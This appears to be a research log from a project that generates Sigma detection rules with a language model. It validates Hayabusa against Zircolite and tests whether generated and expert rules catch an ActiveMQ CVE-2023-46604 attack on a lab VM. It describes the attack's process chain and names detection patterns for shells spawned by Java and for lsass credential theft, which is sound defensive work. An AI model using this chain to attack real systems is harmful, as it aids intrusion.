  checked in R12.2 (a rule loaded or skipped is visible in the counts).
- **Our 16 saved rules converted** (`EVTX Examples/rules-hayabusa/`, local): 16 Sysmon copies, 14 built-in copies
  (none for the in-the-wild post's rule 4, file events; rule 5's built-in copy skipped, its address field has no
  built-in equivalent). The fodhelper rule names the Sysmon channel itself, so its built-in copy demands Sysmon event 1
  and Security 4688 at once and can never fire; the assistant's rules do not name a channel.
- **Setup check (not a result):** the fodhelper rule on `recordings/sysmon.evtx` → 12 detections, the same 12 event
  record numbers as Zircolite. Hayabusa numbers count after R12.2.
- **R12.4 package** for the user's VM: `EVTX Examples/hayabusa-vm-package.zip` (the converted rules + step-by-step
  `RUN_ON_VM.txt`).

## 2026-11-03 — R12.2 tool built (`eval/validate_hayabusa.py`, 20 offline tests; suite 996 pass); two points fixed before the run

Found while building, from probes in a scratch folder (not results): all 138 SigmaHQ rules named by the recordings get
a Sysmon copy from the converter; none is on its ignore list; the converted rule IDs are the IDs in Hayabusa's own pack
(the pack is made by the same converter). The converter collects only files under a folder path containing "rule" and
reads its ignore list from its working folder, so the tool copies the rules into `rules-in` and runs it from its own
folder. Hayabusa reports what it loaded (`Total detection rules`, `Detection rules enabled after channel filter`).

**Fixed before the run:**
1. **Hayabusa's own config excludes 1 of the 138 converted rules** — "Sysmon Configuration Change" (Sysmon event 16),
   listed in `rules/config/exclude_rules.txt` as replaced by a Hayabusa rule. Hayabusa then skips it silently (prints
   "Excluded rules: 1", loads 0 rules, exits 1, writes no file). The default config is kept (not edited): such a rule is
   **not loaded**, listed apart with its reason, like "not converted" — never a disagreement. The same applies to a rule
   on `noisy_rules.txt` or dropped by the channel filter.
2. **Reading of the pass rule** ("no fewer agreements than Zircolite"): Hayabusa's agreements are compared with
   Zircolite's **on the recordings Hayabusa evaluated** (agree + disagree); Zircolite's 134 of 138 overall is reported
   beside it. The events condition is unchanged: the same record numbers as Zircolite on every recording where both
   produced output.

Settings as pinned in R12.1, plus `-K` (no colour; the screen only).

## 2026-11-03 — R12.2 result: Hayabusa PASSED on SigmaHQ's 138 known-answer recordings (after a bug in the tool's first run was found and fixed)

**The first run was invalid — a bug in the tool, not a Hayabusa result.** It converted all 138 rules in one folder.
A SigmaHQ rule's own `related: derived` links survive conversion, so 16 converted files named more than one original,
and 3 recordings ran with **another rule's** copy (`certutil_encode` ran "File In Suspicious Location Encoded To
Base64 Via Certutil.EXE"; `findstr_lsass` ran "Security Tools Keyword Lookup Via Findstr.EXE"; a third a renamed
variant). It printed NOT PASSED (131 of 137; the same events as Zircolite on 135 of 137, the 2 differences being the
wrong rules). Found by checking each converted copy's title against its original before trusting the run. **Fix:**
each rule is converted on its own (a test reproducing the bug first). The invalid rows are kept on disk,
`hayabusa_validation.invalid-mapping.jsonl` (not committed). The pass rule was not changed.

**Result** (`eval/results/hayabusa_validation.jsonl`; Hayabusa v4.3.1, its rules `97b3fd90c`, converter `7999fa1`,
`ruamel.yaml` 0.18.5, SigmaHQ `dc3880459`):
- converter: a Sysmon copy for **138 of 138** rules; each recording ran with its own rule's copy (title check: 0 of
  138 differ);
- **133 agree, 4 disagree, 1 not loaded** ("Sysmon Configuration Change", excluded by Hayabusa's own config);
- **agreement with SigmaHQ's counts: 133 of the 137 evaluated, the same as Zircolite on those 137** (134 of 138
  overall);
- **the same events as Zircolite (by record number) on 137 of 137 recordings** with output from both;
- the 4 disagreements are **exactly Zircolite's 4**, and our matcher's (recordings with more matching events than
  their stated count).

**→ PASSED** (the rule fixed before the run). Three independent ways of applying a Sigma rule — Hayabusa, Zircolite and
our matcher — give the same events on SigmaHQ's known answers. **Scope: Sysmon only**, like Zircolite: the converter's
built-in-log copies (Security 4688 etc.) are not exercised by these recordings, so built-in results (R12.4 on the VM)
are descriptive only. It shows Hayabusa applies a converted rule correctly, not that a rule is good. Tool: 22 offline
tests; suite 998 pass. Next: R12.3 (our 16 rules, Hayabusa vs Zircolite), R12.4 (the user's VM), R12.5.

## 2026-11-03 — R12.3 `[DEMO]`: our 16 saved rules give the same events in Hayabusa and Zircolite (16 of 16)

Tool `eval/compare_engines.py` (`d503f90`; fix `096eee8`): each rule on its own in each engine, Zircolite on the rule
as written, Hayabusa on the converter's Sysmon copy, both with their validated settings; counts and events compared
by record number. **The first run was not a result:** every rule came back "tool error", because the recording path
was given relative and both engines run from their own folders (Hayabusa: "the file … does not exist"). The tool
reported it as tool errors, not as 0 matches; fixed by passing absolute paths (test first) and run again.

**Result** (local, `EVTX Examples/results/hayabusa-vs-zircolite-2026-11-03.jsonl`; Zircolite v4.6.0, Hayabusa v4.3.1,
converter `7999fa1`): **both engines ran all 16 rules and found the same events for 16 of 16.**
- fodhelper: 12 and 12;
- 10-23 set (Rapid7 analysis blog): 0 · 14 · 1,470 · 0 in both;
- 10-27 same blog: 0 · 0 · 0; in-the-wild post: 0 · 0 · 0 · 0 · 0 · 2; Metasploit docs: 0 · 0 — in both.
- 11 of the 16 rules match nothing in either engine, so for them the agreement is trivial; the 5 that match (12, 14,
  1,470, 2) match the same events.

**Reading:** the real-log findings — the 1,470-match false-positive storm, the 14 loose msiexec matches, and 0 of the
11 re-run rules catching the attack (the only 2 matches the server starting) — do not depend on the engine: two
engines validated on SigmaHQ's known answers give the same events. Still a demonstration (one VM, two recordings, a
few runs). Next: R12.4 (the user's VM, live), R12.5 (Hayabusa's own rule pack on the ActiveMQ recording).

## 2026-11-05 — R12.5 `[DEMO]` plan fixed before the run: what counts as the attack, and what counts as caught

Hayabusa's own rule pack has **not** been run on the ActiveMQ recording; this entry comes first. Plan R12 step 5 asks
whether the experts' rules catch the attack, as a reference point for the 0 of 11 of 2026-10-28. That question needs
two definitions the plan did not have.

**Attack events, from the recording alone, before any rule.** The ActiveMQ server = Sysmon process starts (event 1) of
`java.exe` with `activemq` in the command line. Attack events = every Sysmon event of a process descending from a
server process through `ParentProcessGuid`; the server itself is not one. A scratch probe of the recording (not a
result; the tool must reproduce it) gives 2 server starts (records 17503, 17528), one child of the server in the whole
recording, and 8 processes with 11 events, records 17660 to 17691 (`cmd`, `conhost`, `jjs`, `whoami`, `hostname`). Limits: the network
side was not captured, and `ver` is built into `cmd`, so it leaves no process.

**`conhost.exe` does not count.** Windows starts one for console programs, benign ones too, so matching it says nothing
about the attack. The 2 `conhost` events stay listed; **9 events count**.

**Caught** = at least one rule of level **medium or higher** matches at least one counted attack event, with
Hayabusa's defaults. `informational` and `low` hold event labels as well as detections (22 + 6 of the 57 Sysmon rules
in Hayabusa's own folder), so their matches are reported apart and do not count.

**Reported for every rule that matches:** level, counted attack events, `conhost` events, other events. Other events
are **not** called false positives: the recording is the VM's log over 9 days, with the user's own earlier tests in it.
Rows Hayabusa writes without a record number (correlation rules) are listed apart, never counted as either.

**Two runs.** (1) Defaults, with the settings R12.2 validated: the result. (2) Deprecated, unsupported and noisy rules
switched on (`-D -u -n`), listed apart, so that no answer depends on a rule the defaults hide. Hayabusa's exclude list
stays on in both. Rules loaded, and rules dropped by the channel filter, are reported: the recording holds Sysmon only,
so built-in-log rules cannot run, and with events 1, 4, 5 and 16 only, network, file and registry rules cannot fire.

**The same measure on our 15 ActiveMQ rules** (the 4 of 10-23 and the 11 of 10-27), from R12.3's record numbers.

**Reading, fixed now.** Caught: the attack can be seen on this recording from process events alone, so the 0 of 11 is
those rules' shortfall and not only the capture's. Not caught: what was captured limits every rule, ours too. Either
way one attack on one recording. It is **not** a comparison of rule-writing skill: thousands of rules written over years
against a few rules from one report each. No rule is changed or tuned after the run. A committed tool, tests first.

## 2026-11-05 — R12.5 `[DEMO]` result: one expert rule catches the attack at level medium; none of our 15 ActiveMQ rules matches a counted attack event

Tool `eval/pack_on_recording.py` and the plan above were committed first (`6a51161`). This is the only run of the pack
on this recording. Local result: `EVTX Examples/results/hayabusa-pack-activemq-2026-11-05.jsonl`.

**The attack, from the recording alone:** the tool reproduced the probe. 17,691 events; server starts 17503 and 17528;
8 processes; 11 attack events, 9 counted (`conhost` 17661 and 17666 listed, not counted).

**Defaults** (Hayabusa 4.3.1, rules `97b3fd90c`): 4,689 rules loaded, 2,307 after the channel filter; 26 excluded; 12
noisy, 232 deprecated and 42 unsupported left out. 29 rules matched something (high 2, medium 10, low 12, informational 5).
- **Caught, by one rule:** SigmaHQ's "Shell Process Spawned by Java.EXE" (medium), on record 17660, the first step of
  the attack, and on no other event of the recording. Checked with `eval/compare_engines.py` on the original rule:
  Zircolite and Hayabusa both give that one event.
- That is **1 of the 9 counted events** at medium or higher. `whoami` (17685) and `hostname` (17690) match only at low
  ("Local Accounts Discovery", 14 other events; "Suspicious Execution of Hostname", 21 other events). The `jjs.exe`
  step and the later `cmd` steps match only the informational label "Proc Exec".
- The other 11 rules at medium or high match other events only.

**Everything on** (`-D -u -n`): 4,975 loaded, 2,456 after the channel filter; 31 rules matched, 2 more than the defaults,
both low ("Whoami Utility Execution" on 17685; "Process Start From Suspicious Folder", not on the attack). No new rule at
medium or higher, so the answer does not depend on what the defaults hide. No row lacked a record number.

**Our 15 ActiveMQ rules** (all ran): **0 match a counted attack event; not caught.** The 0 of 11 holds under the fixed
definition, and the 4 rules of 10-23 add no catch. Rule 3 of 10-23 (the 1,470) does touch the attack, but only the 2
`conhost` events through `-ForceV1`, among 1,468 other events.

**Reading, as fixed before the run:** the attack can be seen on this recording from process events alone, so the 0 of
11 is those rules' shortfall and not only the capture's. The rule that catches it is generic (any shell under
`java.exe`), dated 2021-12-17 and written with Log4j in mind, so it was not written for this CVE. It fits the failure
kinds of 2026-10-28: our rules follow the details of their input; this one follows a behaviour. That is a pattern
across a few rules, not a tested cause.

**Limits.** One attack, one recording, one rule on one event. A different payload that starts no shell would not match
this rule. Its 0 other events is a weak test of its noise, because few Java programs ran on this VM; SigmaHQ itself lists
false positives for it. Not a comparison of rule-writing skill (plan above).

**Corrections to earlier entries (they stay as written):**
- 2026-10-28 says SigmaHQ has no rule for this CVE in our copy, "so there is no expert rule to compare on this
  recording". The first half holds; the conclusion does not. The rule above is in our copy (`data/sigma`), generic
  rather than for this CVE.
- 2026-10-23 says "EventID 1/5 only". The recording holds events 1 (10,315), 5 (7,347), 4 (28) and 16 (1). Events 4 and
  16 are Sysmon's own service and configuration records, so the reading stands: no network events.

Tool: 26 offline tests in its own file, 3 more in `tests/test_validate_hayabusa.py`; suite 1,036 pass. Next: R12.4 (the
user's VM), R13.

## 2026-11-05 — Correction to 2026-10-23: the fodhelper recording was not fresh, and the 12 matches date from December to February

The 2026-10-23 entry stays as written; this one corrects its fodhelper paragraph. Source: Zircolite's saved output of
that day (`EVTX Examples/results/2026-10-23/`, local).

- **"a fresh recording":** it was not. `sysmon.evtx` is the VM's whole Sysmon log, from 2025-12-15 to 2026-10-23.
- **"9,718 events":** that is what Zircolite kept for the rule's log source. It filtered out 6,809 more, so the file
  holds 16,527 events.
- **When the 12 matches happened:** 2025-12-15 (4), 2026-01-31 (1), 2026-02-19 (7), **none on 2026-10-23**. The check
  found earlier fodhelper activity still in the log, not a run from that day.
- **"the user's own May rule":** the rule file is dated 2025-12-14, the day before the first match.

**What stands:** 12 matches, every one `fodhelper.exe` starting `cmd.exe`, and Hayabusa gives the same 12 (R12.3). The
tools work on a Sysmon log from the user's own VM. **What changes:** this is a check of the tools, not an independent
test of the rule, because the rule and the activity it matched come from the same period of lab work.

**Also: the two recordings are not independent.** `activemq-cve-2023-46604-sysmon.evtx` is the same log exported later
on 2026-10-23: the same days, with more events on the last one (17,691 against 16,527; read with a scratch reader, not
a result). Where R12.3 and other entries say "two recordings", they mean two exports of one VM's log.

## 2026-11-05 — Lab address removed from the current files

The action plan named the lab's Metasploit Pro address and port (added 2026-09-23); the repository is public and lab
details stay out of it. Replaced by neutral words, as on 2026-10-10 for the Spark. It was the only lab detail left in
the current files. The older versions in the history still hold it; the user decides whether to rewrite that history.

## 2026-11-08 — R12.4 package updated before the run; the ablation (R13) moves after the rule-generation work

**R12.4.** Nothing has run on the VM yet; the user runs it. Changes to the package (`EVTX Examples/hayabusa-vm-package.zip`,
local), fixed before the run:
- **The Mac's rule pack and configuration go with it** (`rules-mac`: hayabusa-rules `97b3fd90c`, 5,019 rules and its
  `config`, identical to the Mac's). Both VM runs point Hayabusa's configuration there (`-c`), so its exclusions, noisy
  list and field mappings are the ones R12.2, R12.3 and R12.5 used.
- **Hayabusa's own pack on the live logs is now a planned step** (optional before), compared with R12.5 by record
  number under R12.5's definitions. R12.4's own reading (Plan R12, step 4) is unchanged.
- **`-K`** (no colours) and the console text saved to a file: screen only, as on the Mac.
- **The state of the VM's Sysmon log is recorded first** (event count, oldest and newest record, size limit, whether
  it overwrites old events) and the process-creation audit setting, which the built-in copies need. Both exports
  started at record 1; if the live log's oldest record is later, the events before it are gone, and a match missing
  there is reported as that, not as a disagreement.
- Detections are matched on channel and record number together: Security and Sysmon number their events separately.

**R13 (user, today):** the ablation waits until after the work on rule generation (understanding the attack, then how
it shows in the logs). An ablation describes one frozen pipeline, so it belongs after the changes. The plan drafted on
2026-11-05 was never written into the log and stays undecided.

## 2026-11-08 — R12.4 `[DEMO]` result: on the VM the attack ran on, Hayabusa finds the same events as on the exported recording (every event, for our 4 matching rules and the expert pack's 29)

Tool `eval/compare_live.py` (`5e700d0`; fix of its descriptive view `a79f99f`), with the reading fixed in Plan R12
step 4 and in the entry above, before the run. The user ran the package's two commands on the VM today (Hayabusa
4.3.1, live analysis, the Mac's configuration) and brought back the 5 files (local:
`EVTX Examples/results/hayabusa-vm-2026-11-08/`, with the tool's `comparison.jsonl`).

**The live Sysmon log was complete:** oldest record 1, newest 23,920, 23,920 events, circular with a 64 MB limit,
not full, so nothing before the export was lost. Process-creation auditing was on (success and failure), so Windows'
own Security log records process starts (event 4688).

**Reproduction here first:** the same rule folders on the exported recording give R12.3's events for all 16 Sysmon
copies and R12.5's counts for all 29 expert rules.

**Result** (Sysmon, up to the export's last record, 17,691; matched by record number and time stamp):
- **Our rules: the same events for all 4 rules that match anything** (fodhelper 12; the 10-23 rules 2 and 3: 14 and
  1,470; the in-the-wild post's rule 6: 2), 1,498 events on each side.
- **Hayabusa's own pack: the same events for all 29 rules that match anything**, 18,025 events on each side.
- **The attack, with R12.5's definitions:** caught live by the same expert rule ("Shell Process Spawned by Java.EXE",
  medium, record 17660); none of our rules matches a counted attack event (rule 3 of 10-23 matches only the 2
  `conhost` starts).

**Reported apart, not compared:**
- **After the export** the live log kept growing (record 23,920 when its state was read, 24,918 by the pack's run).
  Our rules match 411 of those events (10-23 rule 3: 400, rule 4: 8, rule 2: 2; in-the-wild rule 6: 1); the pack has
  7,310 detections there.
- **Sysmon network logging was switched on by the user today, before the runs:** Sysmon's configuration-change event
  at 22:10:18 UTC (record 23,266), the first network event 10 s later (record 23,269), 932 network events by the
  pack's run. The 8 matches of the 10-23 rule 4 (any connection to port 80) are among them, so from today; the attack
  of 10-23 has no network events, because logging was off then. With network logging on, that rule fires on every web
  connection.
- **Windows' own Security log (not in the export):** our rules' Security copies match 1,922 events (10-23 rule 3:
  1,903; rule 2: 16; in-the-wild rule 6: 3); the pack matches 15,185 Security events, and events in 14 more logs.
- **Descriptive, post-hoc: other logs linked to the attack's processes** (the same process ID within 1 s of the
  Sysmon process start). The expert rule's Security copy also matches the attack's first step: record 29715, the same
  `cmd.exe` start, which Windows wrote 25 ms before Sysmon's event. Our rule 3's Security copy matches only the 2
  `conhost` starts. **So the first step is caught at medium in two logs, Sysmon and Windows' own; by our rules, in
  neither.** The first comparison run used a time window opening at Sysmon's first attack time stamp and missed that
  event. Its measured parts were the same as above; the tool was fixed (test first) and run again.

**Reading:** the same-system test passes. Our rules and the expert pack give the same events on the VM's live logs as
on the exported recording, so the real-log results so far hold on the system the attack ran on (Dr. Simon's
question, 2026-10-28). It adds what the export lacked: in Windows' own Security log, the expert rule also catches the
first step. Still a demonstration: one VM, one attack, one log exported twice. Tool: 17 offline tests; suite 1,053
pass. **R12 is complete.**

## 2026-11-08 — Diagnosis D1 (rule generation) planned: where does the attack's host behaviour get lost?

**Why.** From today the user's focus is better rule generation: understanding the attack, then how it shows in the
logs. R12.5 and R12.4 showed the one rule that caught the ActiveMQ attack describes a host behaviour visible in process
logs (the server's `java.exe` starting a command shell), and none of our 15 ActiveMQ rules did. As in Phase 2: first
find where the behaviour is lost, then change one thing.

**Runs:** the 4 saved ActiveMQ runs of the web app (`data/sessions.json`, local), all with web search on, as in the
app: `0832d618` (10-23, Rapid7's analysis blog), `2d9fa751` (10-27, the same blog), `c2e969ab` (10-27, Rapid7's post on
attacks seen in the wild), `751a5dfc` (10-27, the Metasploit module's documentation; circular). The 10-23 run did not
save its input text; the 10-27 runs did.

**The reference behaviour** (from the recording, R12.5): the ActiveMQ server's Java process starts a command shell,
which starts further programs (`jjs`, `cmd`, `whoami`, `hostname`). The expert rule that caught it matches any shell
(cmd, PowerShell, pwsh, bash) whose parent is `java.exe`.

**Questions, per run, in pipeline order** (the input; the PoC step; the web step; the attack-vector step; the analysis
step; the example rules retrieved for the rule writer; the rules before and after review):
1. Is the behaviour in the input or in the web findings: the server process starting a shell or another program, or
   how the payload runs commands?
2. Where does it first appear in the pipeline's own outputs, and does it reach the next stages?
3. Where does each stage say the attack shows in the logs (its telemetry choices), and does that include process
   creation?
4. Did a retrieved example rule describe it?
5. Where it was present, why did no rule detect it: dropped, or written in a form that cannot fire?

**Method.** A committed tool writes each run's stage outputs side by side (a trace, local) and marks words for the
behaviour, fixed now in the tool: the parent (`java`, `activemq`, `ProcessBuilder`, `Runtime.exec`, spawn, child or
parent process, `ParentImage`), the child (`cmd`, PowerShell, `pwsh`, `bash`, `/bin/sh`, shell, `jjs`, `whoami`,
`hostname`) and the log (`process_creation`, process creation, `Image`, `CommandLine`, event 4688). The marks help the
reading; they are not a measure. The findings are a reading of 4 runs, reported with short quotes and no rate.

**For what comes after:** ActiveMQ is now a design case. A change this suggests is tested on cases not used to design
it (the 42 Windows/Linux tuning cases for agreement scores, R9.3's two public recordings, any attack the user records
later), with its measures fixed before the run. It must help the model reason about what any attack leaves in the
logs, and add nothing specific to ActiveMQ.

## 2026-11-08 — Diagnosis D1 result: the pipeline understands the host behaviour, but anchors its rules on the exploit's delivery and writes process rules from strings, not from which process starts which

Read with `eval/trace_stages.py` (`3b4be4e`) under the plan above; the trace is local
(`EVTX Examples/results/diagnosis-2026-11-08/trace.md`); counts of the 15 rules from their files. A reading of 4 runs on
one attack, not a rate.

1. **The behaviour is in the inputs and the web findings** (Q1). The analysis blog's proof of concept (the saved input
   of the 10-27 run, 23,372 characters) is a configuration file that makes Java start a program through
   `ProcessBuilder`. The in-the-wild post and the web findings describe the server's `java.exe` starting `cmd.exe`.
2. **The analysis step understands it, in all 4 runs** (Q2). Process creation is the second log-source suggestion each
   time, with `ParentImage` among its fields. Its indicators include "java.exe … observed as parent process in
   exploitation incidents" (in-the-wild run) and "wrapper.exe launching java.exe which then executes cmd.exe" (10-27
   blog run).
3. **The attack-vector step puts it second, by design** (Q3). Its prompt says the primary telemetry of an exploit
   against a network service is where the exploit request arrives: all 4 runs answer `network_connection`, with
   process creation secondary. For the analysis blog its candidate patterns are packet bytes marked `network_payload`.
   Windows logs record at most the connection, not its content.
4. **The rule-writing prompt follows the primary** (Q3, Q5). The first rule takes the analysis's first log source
   (`network_connection` in all 4 runs), and the prompt says at least one rule must target the primary attack vector,
   and that initial-access detection is mandatory when an exploit is described. So **8 of the 15 rules are network
   rules** (all 3 in the 10-27 blog run), and **4 use `NetworkPayload`**, a field Sysmon's network events do not have.
5. **The process rules copy strings; none uses the relation** (Q5). The 6 process rules match command-line strings
   from the reports and web findings (another campaign's msiexec and certutil commands), the ActiveMQ server's own
   start, or packet strings put into a command line (`ClassPathXmlApplicationContext`, `ExceptionResponse`: they are
   in the packet and the XML file, not in any command line). **None of the 15 rules uses `ParentImage`**, although the
   analysis listed it. The rule-writing prompt asks for patterns with quotes; nothing asks which process starts which.
6. **Retrieval had the expert rule and did not bring it** (Q4). "Shell Process Spawned by Java.EXE" is in the retrieval
   index (`data/chroma_db`). The query is the attack summary, which describes the network exploit; the example rules
   retrieved were JNDI and OGNL injection (application logs), mshta, an MSI web install, uncommon destination ports
   and Java remote debugging.
7. **Review made one rule broader** (Q5). In the 10-23 run, review removed the C2 rule's addresses and kept "port 80
   which is a common C2 port": the rule that matched ordinary web traffic in R12.4.

**Reading.** The understanding is not where it breaks: the host behaviour is understood and listed. It breaks when the
understanding becomes a rule. The pipeline anchors on the exploit's delivery, which suits a web exploit (a web-server
log records the request) but not this attack, so the host behaviour stays secondary; and the process rules copy strings
instead of describing which process starts which. In the user's words (understand the attack, then how it shows in
the logs), the second half is the gap.

**Candidate changes** (not decided; one at a time; tested on cases not used here, with measures fixed first):
- **A+B, host footprint first:** the attack-vector step describes where each attack step shows in host logs, as a
  chain of which process starts which, apart from where the exploit arrives; the rule writer anchors at least one rule
  on the first step a host log records, using parent and child fields where the chain shows them. The model reasons;
  code keeps checking log sources against SigmaHQ's table, as now.
- **C, a field check:** code flags a field the chosen log source does not have (such as `NetworkPayload` in
  `network_connection`) and asks once for a fix. The prompt already asks for valid fields, and it still happened.
- **D, the retrieval query:** built from the host footprint instead of the attack summary.

## 2026-11-08 — Change 54 planned (approved by the user): host footprint first

**Why:** Diagnosis D1 (entries above). The pipeline understands the attack's host behaviour, but the rules anchor on
the exploit's delivery and copy strings; `ParentImage` was in 0 of the 15 ActiveMQ rules. Option A+B of D1, chosen by
the user today. Nothing in it names ActiveMQ or any other attack.

**The change:**
1. **Attack-vector step, one new output: `host_footprint`.** Up to 4 steps, in order, in which the attack shows in the
   logs of the machine it runs on, which is not necessarily where its request arrives. Each step: `log_source` (from
   SigmaHQ's tables, as for the primary telemetry), `actor` (the program that acts, such as the attacked service's own
   process), `action` (`starts`, `writes`, `changes`, `connects`, `loads`, `other`), `target`, and `derived_from` (a
   quote from the text, or `inferred_from_class` when the kind of attack implies it). The three invented examples in
   the prompt each get a footprint (placeholders only).
2. **Code:** the stage keeps well-formed steps only (at most 4), records whether each step's log source is on
   SigmaHQ's table (recorded, not enforced, as for the primary telemetry), and formats the steps for the rule writer.
3. **Rule writer:** a new section with the footprint, and one new instruction: at least one rule detects a footprint
   step whose log source is on SigmaHQ's table, in that log source, matching the actor and what it does (for a program
   the actor starts: the actor in `ParentImage`, the program in `Image`); field names from the taxonomy, as now. The
   existing instructions stay.
4. **Coverage check:** records whether a rule uses a footprint step's log source. Recorded only; it does not trigger
   the regeneration.

**Not changed:** the analysis step, retrieval, review and the regeneration triggers (D1's options C and D: later, one
at a time).

**Measures, fixed now:**
- **Cases:** the 42 Windows/Linux tuning cases (`--sample 60 --seed 0`, scope `windows-linux`), page and PoC snapshots,
  no web search. None was used to design this change.
- **Arms:** A = `main` before the change, B = with it; run on the same day, interleaved one case at a time (answers of
  the server drift between sessions, so the October run is not reused). About 4–5 hours, one request at a time.
  `summarise` must give CITABLE for both.
- **Mechanism (must move):** M1, cases where B's footprint has a step on SigmaHQ's table; **M2, cases with at least one
  rule using a parent-process field (`ParentImage`, `ParentCommandLine`), A against B, paired, exact McNemar**; M3
  (adherence), of B's cases with a footprint step on the table, those with a rule in that step's log source, and, for a
  `starts` step, a rule with a parent-process field. A planning look at the October run (scratch, not a result): 9 of
  the 42 cases had a parent-process rule; the gold rule uses such a field in 8.
- **No harm (gate):** S3u, S5u and S1 as the user gets them (first rule), paired, bootstrap 95% CI (`compare_arms`).
- **Keep the change if** M2 rises in B and no gated score is lower with its CI entirely below 0.
- **Also reported:** rules per case, tokens and time, and rules using a field their log source lacks (descriptive).

**Real-attack check after the run `[DEMO]`:** the React2Shell (CVE-2025-55182) and Grixba reports, which are in the
corpus, not in the tuning set, and have a SigmaHQ recording, go through both arms; their rules run on the recordings
(Zircolite and Hayabusa, validated). Reading: does a rule match an event the expert rule matches? React2Shell's expert
rules ("suspicious child process from Node.js") detect the same kind of behaviour as the rule that caught ActiveMQ,
so it is an independent test of the change. The ActiveMQ blog last, as a demonstration only (design case).

**Order:** tests first and the change offline; a 2-case live check that the footprint appears and reaches the rule
writer; the interleaved run (started in the user's Terminal panel, over 2 hours); a committed tool for M1–M3; the
real-attack check; the log and CH6; the user decides.

## 2026-11-08 — Change 54 built offline, on branch `change54-host-footprint` (`39192ab`); `main` unchanged until the user decides

As planned (entry above). On a branch, so that `main` stays arm A of the run. What was built:
- **Attack-vector prompt:** section 4b, `host_footprint` (up to 4 steps: log source from SigmaHQ's tables, actor,
  action from `starts`/`writes`/`changes`/`connects`/`loads`/`other`, target, and a quote or
  `inferred_from_class`); each of the three invented examples gets one footprint line, using only the placeholders the
  copy counter already knows. Nothing before section 4 and nothing else from section 5 on changed (Change 51's
  fingerprints still match; that test now also leaves out the footprint line, the way it leaves out the telemetry
  fields).
- **Stage:** keeps well-formed steps (a log source, and an actor or a target), at most 4, an unknown action as
  `other`, and records `on_table` for each step; recorded, not enforced.
- **Rule writer:** a "Host footprint" section right after the candidate patterns, and instruction 2b: at least one
  rule detects a footprint step whose log source is on SigmaHQ's table, in that log source, with the actor in
  `ParentImage` and the started program in `Image` for a program started (`Image` and `TargetFilename` for a
  file written). Numbered as 2b so that instructions 1–12 keep their numbers.
- **Coverage check:** `host_footprint_covered` (True, False, or None when no step is on the table). Never a warning,
  so it never triggers the regeneration.

Tests first: 16 new offline tests (`tests/test_change54_host_footprint.py`); suite 1,076 pass. **Next:** the 2-case
live check on the Spark (needs the USF VPN and the tunnel), then the interleaved run.

## 2026-11-09 — Change 54 live check: the footprint is written and used in both cases; both parent-process rules describe steps that are not process starts

**Preflight passed** (USF VPN, new tunnel; Ollama 0.34.1, `qwen3-coder:30b` digest `06c1097efce0`, as in October;
context 131,072; tests; smoke CITABLE). **Live check:** branch `change54-host-footprint` (`39192ab`), the first 2 of
the 42 tuning cases (`--sample 60 --seed 0 --scope windows-linux --limit 2`, no web search), local file
`eval/results/c54_livecheck.jsonl` (not committed, not a result). Gates: CITABLE. Time per case 132 s and 128 s.

- **The mechanism works end to end.** Both cases got a footprint of 2 steps, all on SigmaHQ's table; both have a rule
  in a footprint log source (`host_footprint_covered` True) and a first rule with `ParentImage`. CVE-2024-35250 (gold:
  `image_load`): steps in `process_creation` and `image_load`, rules in both. Slingshot (gold: `windows/security`):
  steps in `process_creation` and `network_connection`, 7 rules.
- **But both parent-process rules describe a step that is not a process start.** CVE-2024-35250 is a kernel-driver
  exploit: the footprint's first step says an "exploitation process starts kernel driver interaction via device
  handles", and the rule asks for `cmd.exe` under `explorer.exe` with IOCTL names in the command line (no command line
  holds them). Slingshot: "Winbox Loader starts ipv4.dll"; the rule asks for `Image` ending in `\ipv4.dll` under
  `\Winbox Loader.exe`, but a DLL is loaded, not started (that is `image_load`).

**Reading:** a check of function on 2 cases, not a result. It shows a risk the plan's measures can miss: M2 (rules
with a parent-process field) can rise while the rules get worse, when a step that loads a module or uses a driver is
written as `starts`. The no-harm gate (S3u, S5u) and the real-attack check (React2Shell) are what show rule quality.
The two cases are tuning cases, so any wording changed because of them is disclosed as such.

## 2026-11-09 — Change 54: the footprint wording is clarified before the run (user), because of the live check

**Decision (user, today): clarify first, then run.** The live check (entry above) showed two steps that are not
process starts written as `starts`. Looking again at the prompt, **its own Example A teaches the confusion**: its
first step reads "explorer.exe starts rundll32.exe loading <loader>.dll", a start and a load in one step. The trigger
came from 2 of the 42 tuning cases; the wording below is general and names no case.

**The clarification, fixed now:**
- **Section 4b:** each action defined: `starts` only for a program that runs as its own process; `loads` for a DLL,
  driver or other module a process loads (`image_load`, `driver_load`); and a step is written only when the text shows
  it or the kind of attack implies it, so an attack that starts no new program has no `starts` step.
- **Example A:** the start and the load become two steps (`explorer.exe` starts `rundll32.exe`; `rundll32.exe` loads
  `<loader>.dll` in `image_load`), then the Run-key change.
- **Instruction 2b:** a program started means a process, not a DLL or driver; for a module loaded, the actor in `Image`
  and the module in `ImageLoaded`.
- Code unchanged.

**Check before the run:** 2 cases outside the 42, from the Phase 2 held-out cases (already run in September, so not
taken from the never-run cases kept for a final confirmation): one whose gold rule is a process start, one whose gold
rule is a module or driver load. A check of function, not a result.

**Measures unchanged** (Change 54 plan), plus one descriptive count fixed now: rules that treat a module as a program
(`Image` ending in `.dll` or `.sys` in a `process_creation` rule), in both arms.

## 2026-11-09 — Change 54 second live check (clarified wording, `9e053d9`): no module written as a program, but the footprint's weakest step decides the rule

Branch `change54-host-footprint` at `9e053d9`; 2 Phase 2 held-out cases outside the 42, chosen by their gold rule's
log source before the run (the first in-scope process-start case and the first module-load case in that list):
NotPetya (gold `process_creation`) and "Windows Spooler Service Suspicious Binary Load" (gold `image_load`). Local
file `eval/results/c54_livecheck2.jsonl` (not committed, not a result). Gates: CITABLE.

- **No rule treats a module as a program** this time, and Example A's split is respected.
- **But the steps are still weak where the attack is not a program starting another.** NotPetya: "lsass.exe starts a
  credential extraction tool" (a tool reading `lsass.exe` is a process access, not a start), then PsExec/WMIC
  connecting out. Spooler: "SpoolFool starts the Print Spooler", then the DLL written to the driver folder
  (`file_event`) and the spool directory changed (`registry_event`), which are real; no step for the spooler loading
  the DLL, which is what the gold rule detects.
- **The rule writer met instruction 2b with the first step only.** All 6 rules are `process_creation` (the first
  step's log source), so `host_footprint_covered` is True in both, yet the spooler's file and registry steps got no
  rule. NotPetya's first rule asks for `lsass.exe` with mimikatz commands in its own command line; it scores exact log
  source and detection-field F1 1.0 against the gold, so agreement scores would call it good.
- No rule uses a parent-process field in these 2 cases (in the first live check: 2 of 2).

**Reading** (4 cases, not a result): the footprint is written and used every time, but its quality follows how well
the model understands who acts, which is weakest for attacks that are not a program starting another; and "a rule in
a footprint log source" can be met by the weakest step. M2 alone would not show this; the real-attack check would.

